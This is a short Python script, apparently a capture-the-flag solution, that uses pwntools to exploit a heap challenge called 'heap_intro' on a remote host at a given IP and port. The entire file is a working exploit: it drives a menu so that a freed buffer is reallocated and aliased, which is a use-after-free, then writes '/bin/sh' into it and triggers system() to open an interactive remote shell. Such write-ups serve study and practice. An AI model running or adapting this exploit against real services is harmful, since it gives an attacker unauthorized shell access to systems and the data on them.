from pwn import *

#conn = process("./heap_intro")
conn = remote("143.244.152.111", 42003)

conn.sendline("2")
conn.sendline("1") # free a
conn.sendline("1")
conn.sendline("2") # allocate b, now both a and b have the same address
conn.sendline("3")
conn.sendline("/bin/sh") # put /bin/sh into a, which will now also put it into b
conn.sendline("4") # call system() on b, which now contains /bin/sh

conn.interactive()
